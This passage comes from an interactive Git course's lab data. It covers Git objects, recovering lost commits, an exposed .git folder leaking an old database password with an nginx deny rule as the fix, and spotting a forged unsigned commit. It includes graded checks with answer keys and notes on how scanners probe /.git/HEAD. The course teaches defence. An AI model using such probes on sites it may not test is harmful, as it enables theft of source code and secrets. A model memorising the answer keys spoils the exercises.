`}]},checks:[{id:"head",title:"Which text stands in the file `.git/HEAD`?",type:"answer_submitted",prompt:"One line",accept:["ref: refs/heads/main"],see:{t:"What is in the folder",id:"s-what-is-in-the-folder"},near:[{k:"ans",v:"main",html:"That is the branch. Please give the whole line."},{k:"ans",v:"refs/heads/main",html:"Almost. The line begins with ref and a colon."}],hints:["It is a normal text file. Print it.","<code>cat .git/HEAD</code>","The line is <strong>ref: refs/heads/main</strong>."],learnHtml:"HEAD answers the question where you are. Usually it is not a hash, but the name of a branch. When you switch, Git writes one new line into this file. That is all.",answer:{v:"ref: refs/heads/main"},titleHtml:"Which text stands in the file <code>.git/HEAD</code>?"},{id:"type",title:"Ask Git for the type of the object that `HEAD` points to",type:"simulated_state",condition:"said(/^git cat-file -t /, /^commit/)",see:{t:"Look at objects",id:"s-look-at-objects"},near:[{k:"cmd",re:"^git cat-file HEAD",fl:"",html:"It needs to know what you want: <code>-t</code> for the type, <code>-p</code> for the content, <code>-s</code> for the size."}],hints:["<code>git cat-file</code> with <code>-t</code>, then the name of the object.","<code>git cat-file -t HEAD</code>"],learnHtml:"Everything in the box is an object of one of four types. <code>git cat-file</code> is the tool for looking at them. The option <code>-t</code> stands for type.",answer:{cmds:["git cat-file -t HEAD"]},titleHtml:"Ask Git for the type of the object that <code>HEAD</code> points to"},{id:"tree",title:"Print the content of that commit. What are the first 7 characters of its tree?",type:"answer_submitted",prompt:"Hash",accept:["1c70601","/^1c70601[0-9a-f]*$/"],see:{t:"Look at objects",id:"s-look-at-objects"},near:[{k:"if",cond:"git-cat == commit",html:"Look at the first line, behind the word tree. Seven characters are enough."}],hints:["The option for the content is <code>-p</code>, like print.","<code>git cat-file -p HEAD</code>. The first line starts with tree.","The tree begins with <strong>1c70601</strong>."],learnHtml:"A commit is a small text. It does not contain any file, only the hash of a tree. The parent is the commit before. This is the chain that makes a history out of single commits.",answer:{v:"1c70601"},titleHtml:"Print the content of that commit. What are the first 7 characters of its tree?"},{id:"blob",title:"Go down to the file: print the content of `berths.csv` from its blob, with `git cat-file` and its hash",type:"simulated_state",condition:"said(/^git cat-file (-p|blob) [0-9a-f]{4,40}$/, /3,Kestrel/)",see:{t:"Look at objects",id:"s-look-at-objects"},near:[{k:"cmd",re:"^git cat-file -p HEAD:",fl:"",html:"That works too. For this task, take the hash from the tree and print that."},{k:"cmd",re:"^cat berths",fl:"",html:"That is the file in your folder. The blob is the copy in the box: <code>git cat-file -p</code> and its hash."}],hints:["First print the tree: <code>git cat-file -p &#39;HEAD^{tree}&#39;</code>.","Copy the hash in front of <code>berths.csv</code>, and print it with <code>git cat-file -p</code>.","In one line, if you do not want to copy: <code>git cat-file -p $(git rev-parse HEAD:berths.csv)</code>. For the task, use the hash itself. It starts with 353fd5d."],learnHtml:"The tree is the list of a folder. Each line has a mode, a type, a hash and a name. With the hash of the blob you reach the content. So you have walked the whole way: name, commit, tree, blob.",answer:{cmds:["git cat-file -p 'HEAD^{tree}'","git cat-file -p 353fd5d"]},titleHtml:"Go down to the file: print the content of <code>berths.csv</code> from its blob, with <code>git cat-file</code> and its hash"},{id:"same",title:"Two different files in this version have the same blob. Which one is it, besides `README.md`?",type:"answer_submitted",prompt:"Path",accept:["tools/README.md"],see:{t:"Four kinds of objects",id:"s-four-kinds-of-objects"},near:[{k:"ans",v:"README.md",html:"That is the one in the task. Which other path has the same hash?"},{k:"ans",v:"tools",html:"Please give the whole path of the file."}],hints:["List all files of the commit with their hashes, also in subfolders.","<code>git ls-tree -r HEAD</code>, and look for a hash that appears twice.","The other one is <strong>tools/README.md</strong>."],learnHtml:"A blob does not know its name. Two files with the same content share one blob, and so does the same file in a hundred commits. That is why repositories stay small.",answer:{v:"tools/README.md"},titleHtml:"Two different files in this version have the same blob. Which one is it, besides <code>README.md</code>?"},{id:"hash",title:"Calculate the name that a file with the text `harbour` and a line end would get. First 7 characters?",detail:"`echo harbour | git hash-object --stdin`",type:"answer_submitted",prompt:"Hash",accept:["d454713","/^d454713/"],see:{t:"Four kinds of objects",id:"s-four-kinds-of-objects"},near:[{k:"cmd",re:"^echo -n",fl:"",html:"Without the line end, the content is different, and so is the hash. Use <code>echo</code> without <code>-n</code>."},{k:"cmd",re:"sha1sum",fl:"",html:"Git puts the type and the size in front before it calculates. Use <code>git hash-object</code>."}],hints:["<code>git hash-object</code> calculates it. With <code>--stdin</code> it reads from a pipe.","<code>echo harbour | git hash-object --stdin</code>","It begins with <strong>d454713</strong>."],learnHtml:"The name of an object is calculated only from its content. On your own computer, the same text gives the same hash. Nobody has to give out numbers, and nobody can cheat.",answer:{v:"d454713"},titleHtml:"Calculate the name that a file with the text <code>harbour</code> and a line end would get. First 7 characters?",detailHtml:"<code>echo harbour | git hash-object --stdin</code>"},{id:"write",title:"Put this text into the repository as an object, without a file and without `git add`",type:"simulated_state",condition:"objectsLike(/home/learner/berth-board, /^harbour\\n$/)",see:{t:"Build a commit by hand",id:"s-build-a-commit-by-hand"},near:[{k:"cmd",re:"^echo harbour \\| git hash-object --stdin",fl:"",html:"That only calculates. Add <code>-w</code>."}],hints:["The option is <code>-w</code>, like write.","<code>echo harbour | git hash-object -w --stdin</code>"],learnHtml:"So far you have only calculated. With one more option, Git also stores the object. No name points to it yet, so it is invisible for all normal commands.",answer:{cmds:["echo harbour | git hash-object -w --stdin"]},titleHtml:"Put this text into the repository as an object, without a file and without <code>git add</code>"},{id:"byhand",title:"Make a commit without `git commit`: stage a new file `hello.txt`, write a tree, make a commit from it with `HEAD` as the parent, and move `main` to it",type:"simulated_state",condition:"git-write-tree && git-commit-tree && intree(/home/learner/berth-board, main, hello.txt) && onbranch(/home/learner/berth-board, main) && nothingnew(/home/learner/berth-board)",see:{t:"Build a commit by hand",id:"s-build-a-commit-by-hand"},near:[{k:"if",cond:"staged(/home/learner/berth-board, hello.txt) && git-commit-tree",html:"The commit exists, but no name points to it. <code>git update-ref refs/heads/main</code> and the hash that <code>commit-tree</code> printed."},{k:"if",cond:"staged(/home/learner/berth-board, hello.txt) && git-write-tree",html:"You have the tree. Now <code>git commit-tree</code>, the hash, <code>-p HEAD -m &quot;By hand&quot;</code>."},{k:"if",cond:"intree(/home/learner/berth-board, main, hello.txt) && !git-commit-tree",html:"You used <code>git commit</code>. Take it back with <code>git reset --soft HEAD~1</code>, and do it by hand."}],hints:["<code>echo hello &gt; hello.txt</code>, <code>git add hello.txt</code>, then <code>git write-tree</code> prints a hash.","<code>git commit-tree</code>, that hash, <code>-p HEAD</code>, <code>-m &quot;By hand&quot;</code> prints the hash of the commit. Then <code>git update-ref refs/heads/main</code> and that hash.","In one go: <code>git update-ref refs/heads/main $(git commit-tree $(git write-tree) -p HEAD -m &quot;By hand&quot;)</code>, after <code>git add hello.txt</code>."],learnHtml:"Now you do by hand what <code>git commit</code> does for you: staging area to tree, tree to commit, branch to commit. Watch the graph when you move the branch.",answer:{cmds:["echo hello > hello.txt","git add hello.txt","git write-tree",'git update-ref refs/heads/main $(git commit-tree $(git write-tree) -p HEAD -m "By hand")']},titleHtml:"Make a commit without <code>git commit</code>: stage a new file <code>hello.txt</code>, write a tree, make a commit from it with <code>HEAD</code> as the parent, and move <code>main</code> to it"},{id:"lost",title:"The branch `tide-clock` is deleted, and the reflog does not know it. Which command lists commits that nothing points to?",type:"simulated_state",condition:"said(/^git fsck/, /(dangling|unreachable) commit/)",see:{t:"Lost and found",id:"s-lost-and-found"},near:[{k:"cmd",re:"^git reflog",fl:"",html:"Nothing there. The reflog only knows where your HEAD has been. Use <code>git fsck</code>."},{k:"cmd",re:"^git branch",fl:"",html:"The name is deleted. Search the objects: <code>git fsck</code>."}],hints:["The command is a check of the whole file system of Git: file system check, short fsck.","<code>git fsck --lost-found</code>. The blob in the list is your harbour from before."],learnHtml:"The name of the branch is gone, and the reflog is no help. But the objects are still in the box. Git can walk through all of them and list those that nothing points to.",answer:{cmds:["git fsck --lost-found"]},titleHtml:"The branch <code>tide-clock</code> is deleted, and the reflog does not know it. Which command lists commits that nothing points to?"},{id:"back",title:"Bring the work back: make a branch `tide-clock` at the lost commit Finish the tide clock",type:"simulated_state",condition:"branch(/home/learner/berth-board, tide-clock) && msgLike(/home/learner/berth-board, tide-clock, /^Finish the tide clock/)",see:{t:"Lost and found",id:"s-lost-and-found"},near:[{k:"if",cond:"branch(/home/learner/berth-board, tide-clock)",html:"The branch exists, but at the wrong commit. Move it: <code>git branch -f tide-clock</code> and the hash of the dangling commit."}],hints:["<code>git show</code> with the hash of the dangling commit shows who made it.","<code>git branch tide-clock</code> and the hash.","<code>git branch tide-clock $(git fsck --lost-found 2&gt;/dev/null | grep commit | cut -d&#39; &#39; -f3)</code>"],learnHtml:"Look at what you have found before you give it a name. Only the newest of the lost commits is listed, because the older one hangs on it.",answer:{cmds:["git branch tide-clock $(git fsck --lost-found 2>/dev/null | grep commit | cut -d' ' -f3)"]},titleHtml:"Bring the work back: make a branch <code>tide-clock</code> at the lost commit Finish the tide clock"},{id:"leak",title:"Read `~/mail-from-customer.txt`. In `/srv/www/shop`, `config.php` looks clean. Which password can the customer read in the history?",type:"answer_submitted",prompt:"Password",accept:["lobster-pot-17"],see:{t:"The open .git folder",id:"s-the-open-git-folder"},near:[{k:"ans",v:"getenv('DB_PASS')",html:"That is the clean version. What stood there before? Look at the line with the minus."}],hints:["<code>cd /srv/www/shop</code>, then look at the history of <code>config.php</code>.","<code>git log -p config.php</code>. Look at the lines with a minus.","The password was <strong>lobster-pot-17</strong>."],learnHtml:"Martin did the right thing when he took the password out of the code. But the website was installed with <code>git clone</code>, so everybody can download the history too. You see it with the same commands that a stranger would use after the download.",answer:{v:"lobster-pot-17"},titleHtml:"Read <code>~/mail-from-customer.txt</code>. In <code>/srv/www/shop</code>, <code>config.php</code> looks clean. Which password can the customer read in the history?"},{id:"close",title:"Close the hole in two ways: move the folder `.git` out of `/srv/www/shop`, for example to `~/shop.git`, and add a rule to `~/shop.conf` that refuses everything starting with `/.git`",type:"simulated_state",condition:"gone(/srv/www/shop/.git) && exists(/srv/www/shop/index.html) && has(/home/learner/shop.conf, /location\\s+(~\\*?\\s+|\\^~\\s+)?\\S*\\.git\\S*\\s*\\{[^}]*(deny\\s+all|return\\s+(403|404))/)",see:{t:"The open .git folder",id:"s-the-open-git-folder"},near:[{k:"if",cond:"gone(/srv/www/shop/index.html)",html:"You moved the whole website. Bring the pages back, only <code>.git</code> has to go."},{k:"if",cond:"gone(/srv/www/shop/.git) && !has(/home/learner/shop.conf, /\\.git/)",html:"The folder is gone. Now the second wall: a <code>location</code> block for <code>/.git</code> in <code>~/shop.conf</code>."},{k:"if",cond:"has(/home/learner/shop.conf, /\\.git/) && exists(/srv/www/shop/.git)",html:"The rule is there. Now move the folder: <code>mv /srv/www/shop/.git ~/shop.git</code>."},{k:"if",cond:"has(/home/learner/shop.conf, /\\.git/)",html:"The block needs <code>deny all;</code> or <code>return 404;</code> between the brackets."}],hints:["<code>mv /srv/www/shop/.git ~/shop.git</code> moves the history away. The pages stay.","In <code>~/shop.conf</code>, add a block inside of <code>server { }</code>: <code>location ~ /\\.git { deny all; }</code>.","Without an editor: <code>sed -i &#39;s|^    location / {|    location ~ /\\\\.git {\\n        deny all;\\n    }\\n\\n    location / {|&#39; ~/shop.conf</code>"],learnHtml:"The real solution is that the folder is not there. The rule in the web server is a second wall, for the day when somebody forgets it. And the password has to be changed, because nobody knows who has read it.",answer:{cmds:["mv /srv/www/shop/.git ~/shop.git","sed -i 's|^    location / {|    location ~ /\\\\.git {\\n        deny all;\\n    }\\n\\n    location / {|' ~/shop.conf","cat ~/shop.conf"]},titleHtml:"Close the hole in two ways: move the folder <code>.git</code> out of <code>/srv/www/shop</code>, for example to <code>~/shop.git</code>, and add a rule to <code>~/shop.conf</code> that refuses everything starting with <code>/.git</code>"}],flags:[],quiz:[{id:"q1",prompt:"What does a blob contain?",options:["Only the content of a file","Name and content of a file","A list of files","The difference to the old version"],correct:0,explanation:"The name is in the tree. That is why two files with the same content need only one blob, and why a renamed file costs nothing.",promptHtml:"What does a blob contain?",optionsHtml:["Only the content of a file","Name and content of a file","A list of files","The difference to the old version"],explHtml:"The name is in the tree. That is why two files with the same content need only one blob, and why a renamed file costs nothing."},{id:"q2",prompt:"Why can nobody change an old commit without being noticed?",options:["Because it is encrypted with the key of the person who made it","Because its hash and all later hashes would change","Because the file is read-only","Because the server forbids it"],correct:1,explanation:"The newest hash stands for the whole history before it. Whoever knows the right hash can check everything.",promptHtml:"Why can nobody change an old commit without being noticed?",optionsHtml:["Because it is encrypted with the key of the person who made it","Because its hash and all later hashes would change","Because the file is read-only","Because the server forbids it"],explHtml:"The newest hash stands for the whole history before it. Whoever knows the right hash can check everything."},{id:"q3",prompt:"Where is the branch `main` stored?",options:["In your home folder","In every commit, next to the author","In a database on the server of the hosting site","In a small file with one hash, below `.git`"],correct:3,explanation:"41 characters. Making a branch means writing this small file.",promptHtml:"Where is the branch <code>main</code> stored?",optionsHtml:["In your home folder","In every commit, next to the author","In a database on the server of the hosting site","In a small file with one hash, below <code>.git</code>"],explHtml:"41 characters. Making a branch means writing this small file."},{id:"q4",prompt:"A website answers a request for `/.git/HEAD` with a text that starts with ref:. What does that mean?",options:["The source code can probably be downloaded","The site uses Git to check the passwords of its visitors","Somebody is working on the site right now","The site uses HTTPS"],correct:0,explanation:"The layout of the folder is always the same, so a program can fetch all objects one after the other. Scanners ask every website for this file, day and night. Test that only on sites that you may test.",promptHtml:"A website answers a request for <code>/.git/HEAD</code> with a text that starts with ref:. What does that mean?",optionsHtml:["The source code can probably be downloaded","The site uses Git to check the passwords of its visitors","Somebody is working on the site right now","The site uses HTTPS"],explHtml:"The layout of the folder is always the same, so a program can fetch all objects one after the other. Scanners ask every website for this file, day and night. Test that only on sites that you may test."},{id:"q5",prompt:"How long does Git keep a commit that nothing points to?",options:["One hour","For ever, even after `git gc --prune=now`","Not at all, Git deletes it at once, together with the branch","By default at least two weeks, until `gc` cleans up"],correct:3,explanation:"While the reflog still knows it, it stays even longer: 30 days for unreachable entries. `git gc --prune=now` removes it at once.",promptHtml:"How long does Git keep a commit that nothing points to?",optionsHtml:["One hour","For ever, even after <code>git gc --prune=now</code>","Not at all, Git deletes it at once, together with the branch","By default at least two weeks, until <code>gc</code> cleans up"],explHtml:"While the reflog still knows it, it stays even longer: 30 days for unreachable entries. <code>git gc --prune=now</code> removes it at once."}],groups:[{title:"Open the box",checks:["head","type","tree","blob","same"]},{title:"Write by hand",checks:["hash","write","byhand"]},{title:"Lost and exposed",checks:["lost","back","leak","close"]}],walk:`<ol>
<li>Read <code>.git/HEAD</code>.</li>
<li>Ask for the type of <code>HEAD</code>.</li>
<li>Print the commit and find its tree.</li>
<li>Print the tree, then the blob.</li>
<li>Find two files with one blob.</li>
<li>Hash a text.</li>
<li>Store it.</li>
<li>Build a commit by hand.</li>
<li>Search for lost commits.</li>
<li>Give the work a branch again.</li>
<li>Read the old password in the shop.</li>
<li>Move <code>.git</code> away and add the nginx rule.</li>
</ol>
`,lessonHtml:`<p>Git looks like a complicated program. Inside, it is a simple box: small objects, named by a fingerprint of their content, and a few text files that point to them. Whoever has looked into the box once is no longer afraid of any error message.</p>
<h2 id="s-what-you-ll-learn">What you&#39;ll learn</h2>
<ul>
<li>The four kinds of objects</li>
<li>Follow a commit down to the bytes</li>
<li>Build a commit by hand</li>
<li>Rescue work that nothing points to any more</li>
<li>Why <code>.git</code> on a web server is a serious leak</li>
</ul>
<h2 id="s-what-is-in-the-folder">What is in the folder</h2>
<pre><code class="language-bash">ls .git
</code></pre>
<div class="md-t"><table>
<thead>
<tr>
<th>Name</th>
<th>Content</th>
</tr>
</thead>
<tbody><tr>
<td><code>HEAD</code></td>
<td>where you are: <code>ref: refs/heads/main</code></td>
</tr>
<tr>
<td><code>config</code></td>
<td>the settings of this repository</td>
</tr>
<tr>
<td><code>index</code></td>
<td>the staging area, a binary file</td>
</tr>
<tr>
<td><code>objects/</code></td>
<td>everything that was ever stored</td>
</tr>
<tr>
<td><code>refs/heads/</code>, <code>refs/tags/</code></td>
<td>one small file for each branch and tag</td>
</tr>
<tr>
<td><code>packed-refs</code></td>
<td>many of these names together in one file</td>
</tr>
<tr>
<td><code>logs/</code></td>
<td>the reflog</td>
</tr>
<tr>
<td><code>hooks/</code></td>
<td>scripts that Git runs at certain moments (lab 12)</td>
</tr>
</tbody></table></div>
<h2 id="s-four-kinds-of-objects">Four kinds of objects</h2>
<div class="md-t"><table>
<thead>
<tr>
<th>Object</th>
<th>Contains</th>
</tr>
</thead>
<tbody><tr>
<td><strong>blob</strong></td>
<td>the content of a file. Nothing else, not even its name</td>
</tr>
<tr>
<td><strong>tree</strong></td>
<td>a folder: names, permissions, and the hashes of blobs and other trees</td>
</tr>
<tr>
<td><strong>commit</strong></td>
<td>one tree, the parents, author, committer, message</td>
</tr>
<tr>
<td><strong>tag</strong></td>
<td>a name and a message for another object (annotated tags)</td>
</tr>
</tbody></table></div>
<p>The name of an object is the <strong>SHA-1</strong> hash of its type, its size and its content. The same content always gets the same name, on every computer in the world. So:</p>
<ul>
<li>a file that did not change is stored once, no matter how many commits contain it,</li>
<li>a commit contains the hash of its parent. If somebody changed anything in the past, all later hashes would be different.</li>
</ul>
<p>SHA-1 is old, and researchers can make two files with the same hash since 2017. Git detects the known attack and refuses such files. A successor with SHA-256 exists (<code>git init --object-format=sha256</code>), but few sites support it.</p>
<h2 id="s-look-at-objects">Look at objects</h2>
<pre><code class="language-bash">git cat-file -t HEAD        # the type
git cat-file -p HEAD        # the content, readable
git cat-file -s HEAD        # the size
git ls-tree -r HEAD         # all files of a commit, with their blobs
git rev-parse HEAD:berths.csv     # the hash of one file
</code></pre>
<pre><code>$ git cat-file -p HEAD
tree 7d1e0c5...
parent 91b0a3c...
author Mary Oakley &lt;mary@harbourline.lab&gt; 1794388446 +0000
committer Mary Oakley &lt;mary@harbourline.lab&gt; 1794388446 +0000

Add berth 3
</code></pre>
<p>Object <code>d454713...</code> lies in <code>.git/objects/d4/54713...</code>, compressed with zlib. When there are many, Git puts them together into a <strong>pack</strong> (<code>git gc</code>). Then you do not find single files any more, but <code>cat-file</code> works as before.</p>
<h2 id="s-build-a-commit-by-hand">Build a commit by hand</h2>
<p><code>git commit</code> does five small things. You can do them one by one with the <strong>plumbing</strong> commands. The comfortable commands are called <strong>porcelain</strong>.</p>
<pre><code class="language-bash">echo hello &gt; hello.txt
git add hello.txt                                  # blob, and entry in the index
tree=$(git write-tree)                             # index becomes a tree
c=$(git commit-tree $tree -p HEAD -m &quot;By hand&quot;)    # commit object
git update-ref refs/heads/main $c                  # the branch moves on
</code></pre>
<p><code>git hash-object -w</code> stores a blob without any staging.</p>
<h2 id="s-lost-and-found">Lost and found</h2>
<p>Deleting a branch deletes a name, not the commits. Usually the reflog has the hash. If that is empty too, ask Git to check everything:</p>
<pre><code class="language-bash">git fsck --lost-found
</code></pre>
<pre><code>dangling commit 5c0f1e9...
</code></pre>
<p><strong>Dangling</strong> means: nothing points to it. Look at it with <code>git show</code>, and give it a name again: <code>git branch rescue 5c0f1e9</code>.</p>
<p>Git cleans up from time to time (<code>git gc</code>). It removes only what nothing points to and what is older than two weeks. So: do not wait too long, and do not run <code>git gc --prune=now</code> in a repository where something is missing.</p>
<p><code>git fsck</code> also reports damage. If it says that an object is missing or corrupt, get a fresh clone from somebody else. Every clone is a backup.</p>
<h2 id="s-the-open-git-folder">The open .git folder</h2>
<p>Many websites are installed with <code>git clone</code> or <code>git pull</code> directly in the folder that the web server publishes. Then the server hands out not only the pages, but also <code>/.git/HEAD</code>, <code>/.git/index</code> and all objects. With these files, a stranger can rebuild the <strong>whole source code and its history</strong>: passwords that were removed long ago, names, internal comments.</p>
<p><strong>How attackers notice:</strong> a request for <code>/.git/HEAD</code> or <code>/.git/config</code>. Scanners send it to every address on the internet. You find it in the access log.</p>
<p><strong>How you notice:</strong> ask your own site: <code>curl -I https://shop.example/.git/HEAD</code>. The right answer is 404 or 403.</p>
<p><strong>How to prevent it:</strong></p>
<ol>
<li>Do not publish a working copy. Copy only the files that belong on the web, or publish a subfolder such as <code>public/</code>.</li>
<li>As a second wall, refuse hidden files in the web server. For nginx:</li>
</ol>
<pre><code class="language-nginx">location ~ /\\.git {
    deny all;
}
</code></pre>
<ol start="3">
<li>If it was open: treat every secret in the history as stolen, and change it.</li>
</ol>
<p>Test this only on your own sites, or with written permission.</p>
<h2 id="s-in-the-simulation">In the simulation</h2>
<p>The website <code>shop.example</code> cannot be reached from this computer, so you look at its folder on the disk instead. The hashes here are real: the same content gives the same hash on any computer. Signatures and file system details such as inode numbers are simplified.</p>
<h2 id="s-further-reading">Further reading</h2>
<ul>
<li><a href="https://git-scm.com/book/en/v2/Git-Internals-Git-Objects" target="_blank" rel="noopener noreferrer">Pro Git: Git Objects</a></li>
<li><a href="https://git-scm.com/book/en/v2/Git-Internals-Maintenance-and-Data-Recovery" target="_blank" rel="noopener noreferrer">Pro Git: Maintenance and Data Recovery</a></li>
<li><a href="https://cwe.mitre.org/data/definitions/527.html" target="_blank" rel="noopener noreferrer">CWE-527: Exposure of Version-Control Repository to an Unauthorized Control Sphere</a></li>
</ul>
`,module:"26-git"},{schema_version:1,id:"11-releases",title:"Releases and signatures",summary:"Give a version a name, sign it, publish it with checksums, and unmask a commit that only pretends to be from Mary.",track:"core",difficulty:"intermediate",estimated_minutes:60,tags:["git","tags","signing","release","checksum"],objectives:["Name versions so that others can plan","Sign commits and tags with an SSH key","Check who really made a commit","Build a release from a tag","Verify a download"],standards:{nist:["SP 800-218"],cwe:["CWE-345","CWE-347","CWE-494"],mitre_attack:["T1195.002"]},lesson:"lesson.md",desktop:{machine:"linux",kits:["git"],world:{host:"dev01",ip:"10.20.4.31"},start:"/home/learner/berth-board",apps:["terminal","boatyard","gitgraph","editor","files","guide"],open:["boatyard","terminal"],banner:!1,notify:{title:"From: Mary Oakley",body:"We publish the next version today. Please sign it. And one more thing: somebody asked me why I switched off the checks on Sunday. I was on a boat on Sunday.",icon:"boatyard"},git:{ssh:!0,tab:"hist",hub:{at:"/harbourline/berth-board/commits/main",users:{learner:{signing:[]}},repos:[{name:"harbourline/berth-board",desc:"Which ship lies at which berth of Harbourline",steps:[{c:"Add the berth list",by:"mary",sign:!0,days:60,f:{"berths.csv":`berth,ship,since
1,Albatross,2026-09-01
2,Sandpiper,2026-10-19
`,"README.md":`# Berth board

Which ship lies at which berth of Harbourline.
`,"show.sh":{mode:"100755",data:`#!/usr/bin/env bash
column -t -s, berths.csv
`},"check.conf":`check_names=yes
check_berths=yes
`}},{t:"v1.0.0",msg:"First version",by:"mary",sign:!0},{c:"Fix the order of the columns",by:"paige",sign:!0,days:40,r:{"show.sh":["column -t -s,","column -t -s ,"]}},{t:"v1.0.1",msg:"Repairs the order of the columns",by:"mary",sign:!0},{c:"Add berth 3",by:"paige",sign:!0,days:20,a:{"berths.csv":`3,Kestrel,2026-10-29
`}},{c:"Print the time below the board",by:"lily",sign:!0,days:12,a:{"show.sh":`date '+as of %F %T'
`}},{c:"Switch off the check of the names",by:"mary",days:2.9,r:{"check.conf":["check_names=yes","check_names=no"]}},{c:`Rename the column since to arrival

BREAKING: programs that read the column since must be changed.`,by:"paige",sign:!0,days:1.5,r:{"berths.csv":["ship,since","ship,arrival"]}}]}]},repos:[{path:"/home/learner/berth-board",clone:"hub:harbourline/berth-board",url:"git@boatyard.example:harbourline/berth-board.git"}]},files:[{path:"/home/learner/team-keys.txt",age:3,content:`# keys of the team, collected in person by Mary
mary@harbourline.lab ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIN2U1OTQ1ZTc1YjVjZDVjNzQyYjNmZWQyNmUwOTFhYmI
paige@harbourline.lab ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAINWIyMjRjM2QyNjU1ZmE1OTQ3MThjMzVlZTY3MGVjMTU
martin@harbourline.lab ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIMzk4M2RjYTU3ODQxNTkwOTU2ZjE4Zjg4YmE1MGJjNGR
lily@harbourline.lab ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIYTNkMGM0NTFlNTdhNGJmMTBlNGQ0YWMyYjBmMDBiZjU
ops@harbourline.lab ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIODY3MDczMzQyNDEyOGE2MGJiMWZhMjA1Mjk0MGM4ZDU
`},{path:"/home/learner/Downloads/pump/pump-1.4.0-linux.bin",age:1,content:`pump controller 1.4.0
build 2211
`},{path:"/home/learner/Downloads/pump/pump-1.4.0-arm.bin",age:1,content:`pump controller 1.4.0
build 2211 arm plus something extra
`},{path:"/home/learner/Downloads/pump/pump-1.4.0-manual.txt",age:1,content:`pump controller 1.4.0
build 2211
manual
`},{path:"/home/learner/Downloads/pump/SHA256SUMS",age:1,content:`34869198fdfa26ef3b56cb4b7a20244af35e4086755d82b2be2b2386035026c4  pump-1.4.0-arm.bin
da720b73af61b75e9c78e12fe27d6183f8bb3f5cb98a66757cc93a64427ce1ed  pump-1.4.0-linux.bin
ceea12e158286f4ae598b2a055401ebd5f2f385caad16dd345330f88578c3640  pump-1.4.0-manual.txt
`}]},checks:[{id:"desc",title:"How many commits were made since the newest tag? Ask `git describe`",type:"answer_submitted",prompt:"Number",accept:["4","four"],see:{t:"Tags",id:"s-tags"},near:[{k:"ans",v:"1",html:"That belongs to the name of the tag, v1.0.1. The number stands between the two dashes behind it."}],hints:["Type the command without any option.","<code>git describe</code> prints something like tag, number, hash.","It prints v1.0.1-<strong>4</strong>-g and a hash. The number in the middle is the answer."],learnHtml:"<code>git describe</code> answers the question which version is this? It takes the nearest tag before the current commit, and counts the steps from there.",answer:{v:"4"},titleHtml:"How many commits were made since the newest tag? Ask <code>git describe</code>"},{id:"sem",title:"One of these commits breaks the programs of others. What is the right number for the next version?",type:"answer_submitted",prompt:"x.y.z",accept:["2.0.0","v2.0.0"],see:{t:"Version numbers",id:"s-version-numbers"},near:[{k:"ans",v:"1.1.0",html:"That would be right if everything old still worked. Read the message of the newest commit."},{k:"ans",v:"1.0.2",html:"That is for repairs only. Read the message of the newest commit."},{k:"ans",v:"2.0.1",html:"After a big step, the other two numbers start at zero."}],hints:["<code>git log v1.0.1..</code> shows the commits with their full messages.","A renamed column breaks programs that read it. That is the first number. The others go back to zero.","After 1.0.1 comes <strong>2.0.0</strong>."],learnHtml:"Look at what has changed since the last version. One message contains the word that every user of your program fears. Which of the three numbers stands for that?",answer:{v:"2.0.0"},titleHtml:"One of these commits breaks the programs of others. What is the right number for the next version?"},{id:"trust",title:"Tell Git which keys belong to whom: the list is `~/team-keys.txt`. Then show the log with signatures",type:"simulated_state",condition:'gitconfLike(global, gpg.ssh.allowedsignersfile, /team-keys/) && said(/^git log/, /Good "git" signature for/) || gitconfLike(/home/learner/berth-board, gpg.ssh.allowedsignersfile, /team-keys/) && said(/^git log/, /Good "git" signature for/)',see:{t:"Check",id:"s-check"},near:[{k:"if",cond:"gitconfLike(global, gpg.ssh.allowedsignersfile, /team-keys/)",html:"The list is set. Now <code>git log --show-signature</code>."},{k:"cmd",re:"^git log --show-signature",fl:"",html:"Git asks for a list of trusted keys first. Set <code>gpg.ssh.allowedSignersFile</code> to <code>~/team-keys.txt</code>."}],hints:["The setting is called <code>gpg.ssh.allowedSignersFile</code>, and its value is the path of the list.","<code>git config --global gpg.ssh.allowedSignersFile ~/team-keys.txt</code>","Then <code>git log --show-signature</code>."],learnHtml:"A signature is only useful if you know whose key it is. The list in <code>team-keys.txt</code> was collected by Mary in person. With it, Git can say more than there is a signature: it says from whom.",answer:{cmds:["git config --global gpg.ssh.allowedSignersFile ~/team-keys.txt","git log --show-signature -8"]},titleHtml:"Tell Git which keys belong to whom: the list is <code>~/team-keys.txt</code>. Then show the log with signatures"},{id:"fake",title:"Which commit carries the name of Mary, but not her signature? Give its short hash",type:"answer_submitted",prompt:"Hash",accept:["dcefe22","/^dcefe22[0-9a-f]*$/"],see:{t:"The problem: names are only text",id:"s-the-problem-names-are-only-text"},near:[{k:"if",cond:"gitconfLike(global, gpg.ssh.allowedsignersfile, /team-keys/)",html:"Look for the letter N in the second column. All others are G."}],hints:["A short list helps: <code>git log --format=&#39;%h %G? %an %s&#39;</code>. The letter N means no signature.","Look for the line with N and Mary Oakley.","Its hash is <strong>dcefe22</strong>, with the message Switch off the check of the names."],learnHtml:"Mary signs everything. One commit with her name has no signature, and it switches off a check. She was on a boat that day. Somebody typed her name into the configuration, more was not necessary.",answer:{v:"dcefe22"},titleHtml:"Which commit carries the name of Mary, but not her signature? Give its short hash"},{id:"setup",title:"Set Git up to sign with your SSH key, always",detail:"Three settings: the format, the key, and always.",type:"simulated_state",condition:"gitconfLike(global, gpg.format, /^ssh$/) && gitconfLike(global, user.signingkey, /id_ed25519|ssh-ed25519/) && gitconfLike(global, commit.gpgsign, /^(true|yes|on|1)$/)",see:{t:"Sign",id:"s-sign"},near:[{k:"if",cond:"gitconfLike(global, user.signingkey, /id_ed25519/) && !gitconfLike(global, gpg.format, /ssh/)",html:"Git still wants to use GPG. Set <code>gpg.format</code> to <code>ssh</code>."},{k:"if",cond:"gitconfLike(global, gpg.format, /ssh/) && gitconfLike(global, user.signingkey, /id_ed25519/)",html:"Now make it the rule: <code>git config --global commit.gpgsign true</code>."}],hints:["<code>gpg.format</code> must be <code>ssh</code>, and <code>user.signingkey</code> is the path of the <code>.pub</code> file.","The third setting makes it automatic: <code>commit.gpgsign true</code>.","<code>git config --global gpg.format ssh</code>, <code>git config --global user.signingkey ~/.ssh/id_ed25519.pub</code>, <code>git config --global commit.gpgsign true</code>."],learnHtml:"From today, your commits can prove that they are yours. You 